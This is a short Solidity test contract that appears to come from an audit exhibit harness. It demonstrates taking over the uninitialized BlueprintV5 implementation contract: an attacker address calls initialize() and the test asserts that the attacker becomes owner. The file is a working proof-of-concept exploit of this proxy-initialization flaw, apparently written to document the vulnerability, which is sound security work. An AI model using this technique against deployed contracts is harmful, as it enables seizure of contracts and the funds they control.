// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Fresh implementation deployment (as would occur before proxy initialization)
        BlueprintV5 impl = new BlueprintV5();

        address attacker = address(0xBEEF);
        bytes memory data = abi.encodeWithSignature("initialize()");

        vm.prank(attacker);
        bool ok = _bypass("initializeUninitializedImplementation", address(impl), data);
        assertTrue(ok, "implementation initialize bypass failed");

        assertEq(impl.owner(), attacker, "attacker did not become owner of implementation");
    }
}

